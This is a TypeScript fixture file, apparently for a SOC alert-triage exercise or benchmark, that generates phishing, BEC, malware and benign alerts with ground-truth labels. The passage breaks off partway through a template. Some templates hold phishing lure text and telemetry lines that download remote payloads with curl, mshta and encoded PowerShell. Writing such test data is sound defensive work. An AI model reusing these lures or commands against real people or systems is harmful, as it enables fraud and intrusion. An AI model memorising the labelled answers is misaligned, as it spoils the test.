import type {
  AlertDifficulty,
  AlertType,
  GroundTruthLabel,
  SecurityAlert,
  Severity,
} from '../../types/sentinel.ts';
import { extractEntities } from '../analyzer/deterministicAnalyzer.ts';

interface AlertTemplate {
  type: AlertType;
  category: string;
  difficulty: AlertDifficulty;
  severity: Severity;
  groundTruth: GroundTruthLabel;
  source: string;
  build: (idx: number, user: string, dept: string, ip: string, ts: string) => {
    title: string;
    rawContent: string;
  };
}

const USERS = [
  'alex.rivera',
  'jordan.lee',
  'priya.nair',
  'marcus.chen',
  'elena.kovacs',
  'sam.okonkwo',
  'hannah.kim',
  'david.patel',
  'sofia.martinez',
  'noah.thompson',
  'claire.bennett',
  'tariq.hassan',
];

const DEPTS = ['Finance', 'Engineering', 'People Ops', 'Legal', 'Sales', 'Procurement'];

const EXT_IPS = [
  '185.220.101.44',
  '91.214.124.88',
  '45.142.212.61',
  '194.26.135.12',
  '103.149.93.19',
  '176.123.7.211',
  '193.142.146.77',
  '45.95.147.204',
];

const CORP_IPS = ['10.24.18.42', '10.24.19.105', '172.16.40.18', '198.51.100.22'];

const ALERT_TEMPLATES: AlertTemplate[] = [
  // =========================================================================
  // EASY TIER (16 templates: 8 TP / 8 FP)
  // =========================================================================

  // 1. Credential Harvesting (Easy TP)
  {
    type: 'email',
    category: 'Credential Harvesting',
    difficulty: 'easy',
    severity: 'Critical',
    groundTruth: 'true_positive',
    source: 'M365 Defender Mail Gateway',
    build: (idx, user, _dept, ip, _ts) => ({
      title: `M365 Password Expiry Notice targeting ${user}`,
      rawContent: `From: Microsoft 365 Support <alerts-${idx}@micros0ft-verify.top>
Reply-To: harvest-ops@portal-auth-check.xyz
To: ${user}@sentinelcorp.com
Subject: URGENT: Your Microsoft 365 password expires in 24 hours — Verify immediately
Authentication-Results: spf=fail (sender IP ${ip}) dkim=fail dmarc=fail

Your corporate mailbox will be suspended within 24 hours.
Verify your password and MFA passcode now:
<a href="http://${ip}/auth/m365-login?u=${user}">https://login.microsoftonline.com/auth</a>`,
    }),
  },
  // 2. Double-Extension Malware (Easy TP)
  {
    type: 'malware_detection',
    category: 'Malware Delivery',
    difficulty: 'easy',
    severity: 'Critical',
    groundTruth: 'true_positive',
    source: 'CrowdStrike Falcon EDR',
    build: (idx, user, _dept, ip, _ts) => ({
      title: `Double-Extension Executable Invoice_${idx}.pdf.exe`,
      rawContent: `From: Accounts Payable <billing@paypa1-invoices.click>
To: ${user}@sentinelcorp.com
Subject: Final Notice: Overdue Invoice #INV-${7700 + idx}
Authentication-Results: spf=fail dkim=fail dmarc=fail
Content-Disposition: attachment; filename="Invoice_${7700 + idx}.pdf.exe"

Endpoint EDR quarantined execution attempt by ${user} from host WKSTN-${100 + idx}.
Command: cmd.exe /c powershell -EncodedCommand JABjAGwAaQBlAG4AdAA=
SHA256: a4b8c9d0e1f234567890abcdef1234567890abcdef1234567890abcdef12${String(idx).padStart(2, '0')}
Remote C2 IP: ${ip}`,
    }),
  },
  // 3. PayPal Lookalike Phish (Easy TP)
  {
    type: 'email',
    category: 'Credential Harvesting',
    difficulty: 'easy',
    severity: 'Critical',
    groundTruth: 'true_positive',
    source: 'Proofpoint Email Security',
    build: (idx, user, _dept, ip, _ts) => ({
      title: `PayPal Account Limitation Alert for ${user}`,
      rawContent: `From: PayPal Resolution Center <service@paypa1-security-desk.xyz>
Reply-To: confirm@paypa1-security-desk.xyz
To: ${user}@sentinelcorp.com
Subject: URGENT: Account suspended — Restore access within 12 hours (#PP-${idx})
Authentication-Results: spf=fail dkim=fail dmarc=fail

We detected unauthorized card charges on your corporate PayPal wallet.
Sign in immediately at http://paypa1-security-desk.xyz/restore?ip=${ip} and enter your card PIN.`,
    }),
  },
  // 4. Raw IP Banking Verification Phish (Easy TP)
  {
    type: 'email',
    category: 'Credential Harvesting',
    difficulty: 'easy',
    severity: 'High',
    groundTruth: 'true_positive',
    source: 'Mimecast Secure Email',
    build: (idx, user, _dept, ip, _ts) => ({
      title: `Wire Settlement Hold Notice (#BNK-${idx})`,
      rawContent: `From: Commercial Treasury Support <desk@chase-wire-verify.club>
Reply-To: release@wire-verify-fast.top
To: ${user}@sentinelcorp.com
Subject: Action Required: Verify corporate treasury PIN immediately
Authentication-Results: spf=fail dkim=none dmarc=fail

Your outgoing batch settlement requires immediate password confirmation:
http://${ip}/treasury/login.php?acct=${idx}`,
    }),
  },
  // 5. Malicious ISO Disk Image Dropper (Easy TP)
  {
    type: 'malware_detection',
    category: 'Malware Delivery',
    difficulty: 'easy',
    severity: 'Critical',
    groundTruth: 'true_positive',
    source: 'Microsoft Defender for Endpoint',
    build: (idx, user, dept, ip, _ts) => ({
      title: `Quarantined ISO Archive & Script Execution (${user})`,
      rawContent: `From: Shipping Express <track@dhl-delivery-notice.top>
To: ${user}@sentinelcorp.com
Department: ${dept}
Content-Disposition: attachment; filename="Customs_Waybill_${idx}.iso"
Authentication-Results: spf=fail dkim=fail dmarc=fail

Mounted ISO launched wscript.exe -> curl http://${ip}/drop/loader.ps1
Process terminated by Defender EDR on host LT-${300 + idx}.`,
    }),
  },
  // 6. Fake IT Helpdesk HTML Attachment (Easy TP)
  {
    type: 'email',
    category: 'Credential Harvesting',
    difficulty: 'easy',
    severity: 'High',
    groundTruth: 'true_positive',
    source: 'M365 Defender Mail Gateway',
    build: (idx, user, _dept, _ip, _ts) => ({
      title: `HTML Login Attachment Sent to ${user}`,
      rawContent: `From: IT Voicemail Gateway <voicemail@voicemail-box-sync.icu>
Reply-To: admin@voicemail-box-sync.icu
To: ${user}@sentinelcorp.com
Subject: You have 1 missed encrypted audio message (#VM-${idx})
Authentication-Results: spf=fail dkim=fail dmarc=fail
Content-Disposition: attachment; filename="Voicemail_Player_${idx}.html"

Open the attached HTML player and enter your Microsoft 365 password to decrypt your message.`,
    }),
  },
  // 7. Obvious URL Shortener Prize / Tax Phish (Easy TP)
  {
    type: 'url_click',
    category: 'Phishing Click',
    difficulty: 'easy',
    severity: 'High',
    groundTruth: 'true_positive',
    source: 'Zscaler Secure Web Gateway',
    build: (idx, user, _dept, ip, ts) => ({
      title: `Blocked Redirect to Uncategorized IP Portal (${user})`,
      rawContent: `Web Proxy Alert: User clicked external shortener leading to credential form
Target-User: ${user}@sentinelcorp.com
Timestamp: ${ts}
Initial URL: https://tinyurl.com/tax-refund-claim-${idx}
Final Destination: http://${ip}/irs-verify/ssn-form.html
Verdict-Context: Blocked at proxy POST submission`,
    }),
  },
  // 8. CoinWallet Seed-Phrase Phish (Easy TP)
  {
    type: 'email',
    category: 'Credential Harvesting',
    difficulty: 'easy',
    severity: 'High',
    groundTruth: 'true_positive',
    source: 'Proofpoint Email Security',
    build: (idx, user, _dept, _ip, _ts) => ({
      title: `SSO Token Deactivation Scam Email (${user})`,
      rawContent: `From: Workspace Admin <root@g00gle-workspace-support.work>
Reply-To: support@g00gle-workspace-support.work
To: ${user}@sentinelcorp.com
Subject: FINAL WARNING: Deactivation of corporate account in 2 hours (#GW-${idx})
Authentication-Results: spf=fail dkim=fail dmarc=fail

Enter your recovery codes and password at https://g00gle-workspace-support.work/cancel-deletion`,
    }),
  },
  // 9. Benign Internal Maintenance (Easy FP)
  {
    type: 'email',
    category: 'Internal Mail',
    difficulty: 'easy',
    severity: 'Low',
    groundTruth: 'false_positive',
    source: 'M365 Defender Mail Gateway',
    build: (idx, user, _dept, _ip, _ts) => ({
      title: `Internal IT Maintenance Notice (${user})`,
      rawContent: `From: IT Operations <it-ops@sentinelcorp.com>
Reply-To: it-ops@sentinelcorp.com
To: ${user}@sentinelcorp.com
Subject: Scheduled VPN gateway maintenance — Saturday 02:00 UTC (#CHG-${300 + idx})
Authentication-Results: spf=pass dkim=pass dmarc=pass

Hi team,
Routine firmware patching on our corporate VPN gateway will occur Saturday between 02:00 and 03:00 UTC.
Status updates: https://status.sentinelcorp.com/maintenance
No action required.`,
    }),
  },
  // 10. Benign GitHub PR Review (Easy FP)
  {
    type: 'email',
    category: 'SaaS Notification',
    difficulty: 'easy',
    severity: 'Low',
    groundTruth: 'false_positive',
    source: 'M365 Defender Mail Gateway',
    build: (idx, user, _dept, _ip, _ts) => ({
      title: `GitHub PR Review Notification for ${user}`,
      rawContent: `From: GitHub <notifications@github.com>
Reply-To: noreply@github.com
To: ${user}@sentinelcorp.com
Subject: [sentinelcorp/core-api] Pull Request #${900 + idx} approved
Authentication-Results: spf=pass dkim=pass dmarc=pass

@marcus-chen approved your pull request #${900 + idx}.
View diff: https://github.com/sentinelcorp/core-api/pull/${900 + idx}`,
    }),
  },
  // 11. Benign Jira Ticket Comment (Easy FP)
  {
    type: 'email',
    category: 'SaaS Notification',
    difficulty: 'easy',
    severity: 'Low',
    groundTruth: 'false_positive',
    source: 'M365 Defender Mail Gateway',
    build: (idx, user, dept, _ip, _ts) => ({
      title: `Jira Issue Mention for ${user}`,
      rawContent: `From: Jira Cloud <jira@sentinelcorp.atlassian.net>
Reply-To: noreply@sentinelcorp.atlassian.net
To: ${user}@sentinelcorp.com
Subject: [JIRA] (ENG-${1200 + idx}) ${dept} API Latency Investigation updated
Authentication-Results: spf=pass dkim=pass dmarc=pass

Jordan Lee commented on ENG-${1200 + idx}: "P95 latency returned to normal after cache warm-up."
View issue: https://sentinelcorp.atlassian.net/browse/ENG-${1200 + idx}`,
    }),
  },
  // 12. Benign Zoom Calendar Invite (Easy FP)
  {
    type: 'email',
    category: 'Internal Mail',
    difficulty: 'easy',
    severity: 'Low',
    groundTruth: 'false_positive',
    source: 'M365 Defender Mail Gateway',
    build: (idx, user, dept, _ip, _ts) => ({
      title: `Weekly ${dept} Standup Calendar Update (${user})`,
      rawContent: `From: Calendar <calendar-noreply@sentinelcorp.com>
Reply-To: calendar-noreply@sentinelcorp.com
To: ${user}@sentinelcorp.com
Subject: Invitation: Weekly ${dept} Sync — Thursday 10:00 AM PT (#MTG-${idx})
Authentication-Results: spf=pass dkim=pass dmarc=pass

Join Zoom Meeting: https://sentinelcorp.zoom.us/j/948102349${idx}`,
    }),
  },
  // 13. Benign Confluence Page Edit (Easy FP)
  {
    type: 'email',
    category: 'SaaS Notification',
    difficulty: 'easy',
    severity: 'Low',
    groundTruth: 'false_positive',
    source: 'M365 Defender Mail Gateway',
    build: (idx, user, _dept, _ip, _ts) => ({
      title: `Confluence Runbook Edit Notification (${user})`,
      rawContent: `From: Confluence <confluence@sentinelcorp.atlassian.net>
Reply-To: noreply@sentinelcorp.atlassian.net
To: ${user}@sentinelcorp.com
Subject: On-Call Runbook v${idx} edited by Priya Nair
Authentication-Results: spf=pass dkim=pass dmarc=pass

View changes: https://sentinelcorp.atlassian.net/wiki/spaces/SRE/pages/4401${idx}`,
    }),
  },
  // 14. Benign Google Docs Comment Notification (Easy FP)
  {
    type: 'email',
    category: 'SaaS Notification',
    difficulty: 'easy',
    severity: 'Low',
    groundTruth: 'false_positive',
    source: 'Proofpoint Email Security',
    build: (idx, user, dept, _ip, _ts) => ({
      title: `Workspace Doc Comment Alert for ${user}`,
      rawContent: `From: Google Docs <comments-noreply@docs.google.com>
Reply-To: comments-noreply@docs.google.com
To: ${user}@sentinelcorp.com
Subject: Q4 ${dept} Roadmap Draft — New comment from Hannah Kim (#${idx})
Authentication-Results: spf=pass dkim=pass dmarc=pass

Hannah Kim mentioned you in Q4 ${dept} Roadmap Draft.
Open document: https://docs.google.com/document/d/1aBcDeFgHiJk_${idx}/edit`,
    }),
  },
  // 15. Benign CI/CD Build Status Alert (Easy FP)
  {
    type: 'email',
    category: 'Engineering Telemetry',
    difficulty: 'easy',
    severity: 'Low',
    groundTruth: 'false_positive',
    source: 'M365 Defender Mail Gateway',
    build: (idx, user, _dept, _ip, _ts) => ({
      title: `CI Pipeline Succeeded (#BLD-${idx})`,
      rawContent: `From: GitHub Actions <notifications@github.com>
Reply-To: noreply@github.com
To: ${user}@sentinelcorp.com
Subject: [sentinelcorp/web-portal] Run succeeded: main-deploy (#${5000 + idx})
Authentication-Results: spf=pass dkim=pass dmarc=pass

All unit and integration checks passed on commit 8f4c2a${idx}.
Logs: https://github.com/sentinelcorp/web-portal/actions/runs/${5000 + idx}`,
    }),
  },
  // 16. Benign Corporate Travel Booking Receipt (Easy FP)
  {
    type: 'email',
    category: 'Corporate Vendor',
    difficulty: 'easy',
    severity: 'Low',
    groundTruth: 'false_positive',
    source: 'Proofpoint Email Security',
    build: (idx, user, _dept, _ip, _ts) => ({
      title: `Approved Trip Confirmation for ${user}`,
      rawContent: `From: Navan Travel <itineraries@navan.com>
Reply-To: support@navan.com
To: ${user}@sentinelcorp.com
Subject: Confirmed Itinerary: SFO -> ORD (#NVN-${8100 + idx})
Authentication-Results: spf=pass dkim=pass dmarc=pass

Your corporate travel booking has been ticketed. View receipt in the Navan app: https://app.navan.com/trips/${8100 + idx}`,
    }),
  },

  // =========================================================================
  // MEDIUM TIER (20 templates: 10 TP / 10 FP)
  // =========================================================================

  // 17. Okta Lookalike + Shortener (Medium TP)
  {
    type: 'email',
    category: 'Credential Harvesting',
    difficulty: 'medium',
    severity: 'High',
    groundTruth: 'true_positive',
    source: 'Proofpoint Email Security',
    build: (idx, user, _dept, _ip, _ts) => ({
      title: `Okta SSO Re-Authentication Notice for ${user}`,
      rawContent: `From: Okta Identity Desk <sso-notice@0kta-identity.work>
Reply-To: okta-reset@0kta-identity.work
To: ${user}@sentinelcorp.com
Subject: Action Required: New device MFA sync required (#OKT-${1000 + idx})
Authentication-Results: spf=softfail dkim=fail dmarc=fail

A new iOS device attempted to register MFA on your SentinelCorp SSO profile.
If this was not you, confirm your credentials immediately via our secure link: https://bit.ly/3ssoCheck${idx}`,
    }),
  },
  // 18. Business Email Compromise Reply-To Spoof (Medium TP)
  {
    type: 'email',
    category: 'Business Email Compromise',
    difficulty: 'medium',
    severity: 'High',
    groundTruth: 'true_positive',
    source: 'Mimecast Secure Email',
    build: (idx, user, dept, _ip, _ts) => ({
      title: `Executive Wire Transfer Spoof to ${user}`,
      rawContent: `From: Dana Chen <dana.chen@sentinelcorp.com>
Reply-To: dana.chen.exec@fastmail-desk.support
To: ${user}@sentinelcorp.com
Subject: Confidential Request — Urgent Vendor Settlement (${dept})
Authentication-Results: spf=softfail dkim=none dmarc=fail

Hi ${user.split('.')[0]},
I am in a closed board session and cannot answer calls. Please initiate an urgent wire transfer of $${24000 + idx * 150} for our advisory vendor before 4:30 PM today.
Reply here once processed and I will send the internal PO reference.`,
    }),
  },
  // 19. Macro Document Execution (Medium TP)
  {
    type: 'malware_detection',
    category: 'Malware Delivery',
    difficulty: 'medium',
    severity: 'High',
    groundTruth: 'true_positive',
    source: 'Microsoft Defender for Endpoint',
    build: (idx, user, dept, ip, _ts) => ({
      title: `XLSM Macro Child Process Execution by ${user}`,
      rawContent: `Alert: Office macro spawned child script interpreter
Target-User: ${user}@sentinelcorp.com
Department: ${dept}
Attachment: Q4_Budget_Adjustment_${idx}.xlsm
Process: EXCEL.EXE -> powershell -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA
Outbound Connection Attempt: http://${ip}/stage2/payload.bin
SHA256: 9f86d081884c7d659a2feaa0c55ad015a3bf4f1b2b0b822cd15d6c15b0f00a${String(idx).padStart(2, '0')}`,
    }),
  },
  // 20. Impossible Travel + MFA Fatigue (Medium TP)
  {
    type: 'login_anomaly',
    category: 'Account Takeover',
    difficulty: 'medium',
    severity: 'High',
    groundTruth: 'true_positive',
    source: 'Okta Identity Threat Protection',
    build: (idx, user, _dept, ip, ts) => ({
      title: `Impossible Travel & MFA Push Burst for ${user}`,
      rawContent: `Event: Impossible travel sign-in followed by 11 denied MFA pushes and 1 approval
Target-User: ${user}@sentinelcorp.com
Timestamp: ${ts}
Previous Login: San Francisco, US (10.24.18.42) 14 minutes prior
Anomalous IP: ${ip} (ASN: Unknown Hosting VPS, Bucharest RO)
Session Risk: High · Legacy IMAP auth attempted (#LOG-${idx})`,
    }),
  },
  // 21. Punycode Homoglyph URL Click (Medium TP — required by alerts.test.ts)
  {
    type: 'url_click',
    category: 'Phishing Click',
    difficulty: 'medium',
    severity: 'High',
    groundTruth: 'true_positive',
    source: 'Zscaler Secure Web Gateway',
    build: (idx, user, dept, ip, ts) => ({
      title: `User ${user} clicked homoglyph credential URL`,
      rawContent: `Web Proxy Alert: Flagged credential form POST
Target-User: ${user}@sentinelcorp.com
Department: ${dept}
Timestamp: ${ts}
Clicked URL: https://xn--microsft-1qa.com/oauth2/authorize?rid=${idx}
Referrer: webmail-preview
Destination IP: ${ip}`,
    }),
  },
  // 22. Vendor Invoice Redirect With Typo Domain (Medium TP)
  {
    type: 'email',
    category: 'Vendor Impersonation',
    difficulty: 'medium',
    severity: 'High',
    groundTruth: 'true_positive',
    source: 'Proofpoint Email Security',
    build: (idx, user, _dept, _ip, _ts) => ({
      title: `Updated Supplier Remittance Notice (#AP-${idx})`,
      rawContent: `From: Billing Desk <ar@northstar-suppl1ers.com>
Reply-To: settlements@northstar-suppl1ers.com
To: ${user}@sentinelcorp.com
Subject: Updated ACH Instructions for PO #882${idx}
Authentication-Results: spf=pass dkim=none dmarc=fail

Due to our treasury bank migration, please route upcoming invoice payments to our new regional trust account listed in https://northstar-suppl1ers.com/remit/${idx}.`,
    }),
  },
  // 23. Malicious OAuth App Consent Lure (Medium TP)
  {
    type: 'email',
    category: 'OAuth Consent Phishing',
    difficulty: 'medium',
    severity: 'High',
    groundTruth: 'true_positive',
    source: 'M365 Defender Mail Gateway',
    build: (idx, user, _dept, _ip, _ts) => ({
      title: `Third-Party Mail Sync App Invitation (${user})`,
      rawContent: `From: Productivity Connector <noreply@sync-workspace-app.io>
Reply-To: support@sync-workspace-app.io
To: ${user}@sentinelcorp.com
Subject: Grant permissions to Calendar & Mail Sync Plugin (#APP-${idx})
Authentication-Results: spf=softfail dkim=none dmarc=none

Authorize "MailArchive-Pro" to read mailbox items and SharePoint files (offline_access, Mail.ReadWrite):
https://sync-workspace-app.io/oauth/consent?tenant=sentinelcorp&u=${user}`,
    }),
  },
  // 24. QR Code MFA Bypass Email (Medium TP)
  {
    type: 'email',
    category: 'Quishing',
    difficulty: 'medium',
    severity: 'High',
    groundTruth: 'true_positive',
    source: 'Mimecast Secure Email',
    build: (idx, user, _dept, _ip, _ts) => ({
      title: `MFA QR Migration Request for ${user}`,
      rawContent: `From: Security Enrollment <enroll@authenticator-reset.org>
Reply-To: enroll@authenticator-reset.org
To: ${user}@sentinelcorp.com
Subject: Required: Re-scan corporate authenticator token before Friday (#QR-${idx})
Authentication-Results: spf=fail dkim=none dmarc=fail

Mobile push notifications are being retired for your department. Scan the QR portal at https://authenticator-reset.org/qr?id=${idx} and enter your current 6-digit OTP.`,
    }),
  },
  // 25. Compromised SSH Jump Host Credential Reuse (Medium TP)
  {
    type: 'login_anomaly',
    category: 'Credential Abuse',
    difficulty: 'medium',
    severity: 'High',
    groundTruth: 'true_positive',
    source: 'AWS GuardDuty & Okta',
    build: (idx, user, _dept, ip, ts) => ({
      title: `Root API Token Use From Unrecognized ASN (${user})`,
      rawContent: `Event: IAM GetCallerIdentity & ListBuckets burst from external proxy
Target-User: ${user}-cli@sentinelcorp.com
Timestamp: ${ts}
Source IP: ${ip} (Tor exit node / unlisted ASN)
User-Agent: boto3/1.34.0 Python/3.11
Policy Alert: Token invoked sts:AssumeRole into prod-billing-ro (#IAM-${idx})`,
    }),
  },
  // 26. LNK Script Dropper via Cloud Share (Medium TP)
  {
    type: 'malware_detection',
    category: 'Malware Delivery',
    difficulty: 'medium',
    severity: 'High',
    groundTruth: 'true_positive',
    source: 'CrowdStrike Falcon EDR',
    build: (idx, user, _dept, ip, _ts) => ({
      title: `Shortcut LNK Spawning mshta.exe on ${user} Host`,
      rawContent: `Endpoint Telemetry: Suspicious shortcut execution from Downloads folder
Target-User: ${user}@sentinelcorp.com
File: Q4_Compensation_Review_${idx}.lnk
Parent: explorer.exe -> mshta.exe http://${ip}/hta/stage1.hta
Host: MBP-${200 + idx} · Blocked outbound staging fetch`,
    }),
  },
  // 27. Benign Corporate VPN Switch (Medium FP)
  {
    type: 'login_anomaly',
    category: 'Network Change',
    difficulty: 'medium',
    severity: 'Low',
    groundTruth: 'false_positive',
    source: 'Okta Identity Threat Protection',
    build: (idx, user, _dept, _ip, ts) => ({
      title: `Corporate VPN IP Switch for ${user}`,
      rawContent: `Event: New IP detected on managed corporate device
Target-User: ${user}@sentinelcorp.com
Timestamp: ${ts}
Source IP: ${CORP_IPS[idx % CORP_IPS.length]} (SentinelCorp Corporate VPN Egress)
MFA Status: Hardware FIDO2 WebAuthn Verified
Device Posture: Compliant · Managed MDM`,
    }),
  },
  // 28. Benign Scheduled Nightly S3 Backup (Medium FP)
  {
    type: 'data_exfiltration',
    category: 'Scheduled Automation',
    difficulty: 'medium',
    severity: 'Medium',
    groundTruth: 'false_positive',
    source: 'Netskope Cloud DLP',
    build: (idx, user, _dept, _ip, ts) => ({
      title: `Scheduled Encrypted Backup Job (${user}-svc)`,
      rawContent: `DLP Notice: High-volume encrypted transfer to approved AWS S3 bucket
Target-User: svc-backup-${user.split('.')[0]}@sentinelcorp.com
Timestamp: ${ts}
Volume: 3.1 GB (nightly_snapshot_${idx}.tar.gz.enc)
Destination: https://s3.us-west-2.amazonaws.com/sentinelcorp-backups/
Change Ticket: CHG-99${idx} · Approved service account`,
    }),
  },
  // 29. Legitimate DocuSign Vendor NDA (Medium FP)
  {
    type: 'email',
    category: 'Legal Workflow',
    difficulty: 'medium',
    severity: 'Low',
    groundTruth: 'false_positive',
    source: 'Proofpoint Email Security',
    build: (idx, user, dept, _ip, _ts) => ({
      title: `DocuSign Completed Envelope for ${dept} (${user})`,
      rawContent: `From: DocuSign via SentinelCorp Legal <dse_na4@docusign.net>
Reply-To: legal-ops@sentinelcorp.com
To: ${user}@sentinelcorp.com
Subject: Completed: ${dept} Master Services Agreement (#DSE-${3100 + idx})
Authentication-Results: spf=pass dkim=pass dmarc=pass

All parties have signed the ${dept} Master Services Agreement. Download your signed PDF copy:
https://na4.docusign.net/Signing/MTRedeem/v1/completed-${idx}`,
    }),
  },
  // 30. Legitimate Okta Push Retry After Wi-Fi Roam (Medium FP)
  {
    type: 'login_anomaly',
    category: 'Network Change',
    difficulty: 'medium',
    severity: 'Low',
    groundTruth: 'false_positive',
    source: 'Okta Identity Threat Protection',
    build: (idx, user, _dept, _ip, ts) => ({
      title: `Repeated MFA Verification on Managed Laptop (${user})`,
      rawContent: `Event: Two MFA push retries succeeded within 45 seconds
Target-User: ${user}@sentinelcorp.com
Timestamp: ${ts}
Source IP: ${CORP_IPS[idx % CORP_IPS.length]} (San Francisco Corporate Wi-Fi)
MFA Factor: Okta FastPass Biometric + Managed Certificate
Device Status: MDM Compliant`,
    }),
  },
  // 31. Legitimate Cloud Drive Share From Known Partner (Medium FP)
  {
    type: 'email',
    category: 'Partner Collaboration',
    difficulty: 'medium',
    severity: 'Low',
    groundTruth: 'false_positive',
    source: 'M365 Defender Mail Gateway',
    build: (idx, user, dept, _ip, _ts) => ({
      title: `Box Shared Folder Notification (${dept})`,
      rawContent: `From: Box <noreply@box.com>
Reply-To: noreply@box.com
To: ${user}@sentinelcorp.com
Subject: External Counsel shared "2026_${dept}_Audit_Evidence_${idx}" with you
Authentication-Results: spf=pass dkim=pass dmarc=pass

Approved vendor partner@deloitte.com invited you to collaborate. Access via https://sentinelcorp.app.box.com/folder/${8800 + idx}`,
    }),
  },
  // 32. Legitimate Terraform State Sync (Medium FP)
  {
    type: 'data_exfiltration',
    category: 'Scheduled Automation',
    difficulty: 'medium',
    severity: 'Low',
    groundTruth: 'false_positive',
    source: 'Netskope Cloud DLP',
    build: (idx, user, _dept, _ip, ts) => ({
      title: `Terraform Cloud State Upload by CI Runner (${user})`,
      rawContent: `DLP Log: Automated JSON artifact uploaded to HashiCorp Terraform Cloud
Actor: ci-terraform-prod@sentinelcorp.com (triggered by ${user})
Timestamp: ${ts}
Volume: 18 MB (plan_artifact_${idx}.tfstate.enc)
Destination: https://app.terraform.io/api/v2/runs/run-${idx}
Approval: GitHub PR #${400 + idx} merged by 2 reviewers`,
    }),
  },
  // 33. Legitimate Legal Hold eDiscovery Export (Medium FP)
  {
    type: 'data_exfiltration',
    category: 'Compliance Operations',
    difficulty: 'medium',
    severity: 'Medium',
    groundTruth: 'false_positive',
    source: 'Netskope Cloud DLP',
    build: (idx, user, _dept, _ip, ts) => ({
      title: `Purview eDiscovery Export by Legal Ops (${user})`,
      rawContent: `DLP Notice: Bulk PST/CSV export within authorized Microsoft Purview Legal Hold workspace
Operator: ${user}@sentinelcorp.com (Role: eDiscovery Administrator)
Timestamp: ${ts}
Volume: 1.4 GB · Case Ticket: LEGAL-HOLD-2026-${idx}
Destination: https://compliance.microsoft.com/ediscovery/export/${idx}`,
    }),
  },
  // 34. Legitimate Authorized Pentest Vulnerability Scanner (Medium FP)
  {
    type: 'url_click',
    category: 'Security Operations',
    difficulty: 'medium',
    severity: 'Low',
    groundTruth: 'false_positive',
    source: 'Zscaler Secure Web Gateway',
    build: (idx, user, _dept, _ip, ts) => ({
      title: `Security Verification Sandbox Request (${user})`,
      rawContent: `Proxy Notice: Analyst opened isolated sandbox inspection URL
Target-User: ${user}@sentinelcorp.com (SOC Analyst)
Timestamp: ${ts}
URL: https://urlscan.io/result/01928374-${idx}/
Network Segment: Isolated SOC Analysis VLAN (10.99.4.12)
Change Ref: SECOPS-SANDBOX`,
    }),
  },
  // 35. Legitimate HR Workday Offer Approval Link (Medium FP)
  {
    type: 'email',
    category: 'HR Operations',
    difficulty: 'medium',
    severity: 'Low',
    groundTruth: 'false_positive',
    source: 'Proofpoint Email Security',
    build: (idx, user, dept, _ip, _ts) => ({
      title: `Workday Approval Queue: ${dept} Requisition (#REQ-${idx})`,
      rawContent: `From: Workday Notifications <sentinelcorp@myworkday.com>
Reply-To: noreply@myworkday.com
To: ${user}@sentinelcorp.com
Subject: Approval awaited: ${dept} Senior Engineer Offer (#REQ-${idx})
Authentication-Results: spf=pass dkim=pass dmarc=pass

Review the compensation approval inside Workday SSO:
https://wd5.myworkday.com/sentinelcorp/d/task/${6200 + idx}.htmld`,
    }),
  },
  // 36. Legitimate SaaS Status Outage Bulletin (Medium FP)
  {
    type: 'email',
    category: 'Vendor Notification',
    difficulty: 'medium',
    severity: 'Low',
    groundTruth: 'false_positive',
    source: 'M365 Defender Mail Gateway',
    build: (idx, user, _dept, _ip, _ts) => ({
      title: `Cloudflare Incident Resolved Notice (${user})`,
      rawContent: `From: Cloudflare Status <noreply@notify.cloudflarestatus.com>
Reply-To: noreply@cloudflarestatus.com
To: ${user}@sentinelcorp.com
Subject: [Resolved] Elevated 5xx errors in US-West POP (#CF-${idx})
Authentication-Results: spf=pass dkim=pass dmarc=pass

Root cause mitigated at 04:18 UTC. Incident post-mortem: https://www.cloudflarestatus.com/incidents/cf-${idx}`,
    }),
  },

  // =========================================================================
  // HARD TIER (28 templates: 16 TP / 12 FP)
  // Covers:
  //   1. BEC & CEO-fraud with NO links (5 TP)
  //   2. Spear-phishing with clean grammar & zero obvious signals (3 TP)
  //   3. Credential harvesting on legitimate-looking domains (3 TP)
  //   4. Urgent/scary marketing, HR & security false-positive notifications (8 FP)
  //   5. Compromised-account internal emails (3 TP)
  //   6. Malformed or multi-language emails/alerts (2 TP + 4 FP)
  // =========================================================================

  // --- 1. No-link BEC & CEO Fraud (5 Hard TP) ---
  // 37. CEO M&A Retainer Request — Zero Links, Zero Attachments
  {
    type: 'email',
    category: 'BEC No-Link CEO Fraud',
    difficulty: 'hard',
    severity: 'High',
    groundTruth: 'true_positive',
    source: 'M365 Defender Mail Gateway',
    build: (idx, user, _dept, _ip, _ts) => ({
      title: `Discreet Advisory Settlement Inquiry for ${user}`,
      rawContent: `From: Dana Chen <dchen.executive@gmail.com>
Reply-To: dchen.executive@gmail.com
To: ${user}@sentinelcorp.com
Subject: Quick check before my Zurich call
Authentication-Results: spf=pass dkim=pass dmarc=pass

Hi ${user.split('.')[0]},
Are you at your desk? I need our finance team to prepare a confidential acquisition retainer today ($${38500 + idx * 100}) under NDA Project Kestrel.
Please do not discuss this with other directors until the signing call wraps at 5 PM. Reply when ready and I will send the legal counsel banking memo.`,
    }),
  },
  // 38. Payroll Direct Deposit Update — Clean Gmail Headers, No Links
  {
    type: 'email',
    category: 'BEC No-Link Payroll Redirect',
    difficulty: 'hard',
    severity: 'Medium',
    groundTruth: 'true_positive',
    source: 'M365 Defender Mail Gateway',
    build: (idx, user, _dept, _ip, _ts) => ({
      title: `Payroll Direct Deposit Change Request (${user})`,
      rawContent: `From: ${user.replace('.', ' ')} <${user}.personal@gmail.com>
Reply-To: ${user}.personal@gmail.com
To: payroll@sentinelcorp.com
Subject: Quick update to my direct deposit routing before Friday run
Authentication-Results: spf=pass dkim=pass dmarc=pass

Hello Payroll team,
I recently switched checking accounts and need to update my direct deposit routing details before this week's cycle (#PR-${idx}). Could you please update my account or tell me which routing fields to reply with? Thanks!`,
    }),
  },
  // 39. Lookalike Vendor CFO Wire Change — Zero Links, Clean Grammar, SPF/DKIM Pass
  {
    type: 'email',
    category: 'BEC No-Link Vendor Fraud',
    difficulty: 'hard',
    severity: 'High',
    groundTruth: 'true_positive',
    source: 'Proofpoint Email Security',
    build: (idx, user, dept, _ip, _ts) => ({
      title: `${dept} Supplier Bank Change Correspondence (#VND-${idx})`,
      rawContent: `From: Martin Halvorsen <m.halvorsen@acrne-holdings.com>
Reply-To: m.halvorsen@acrne-holdings.com
To: ${user}@sentinelcorp.com
Subject: Re: Q4 ${dept} Retainer Invoice #441${idx}
Authentication-Results: spf=pass dkim=pass dmarc=pass

Good morning ${user.split('.')[0]},
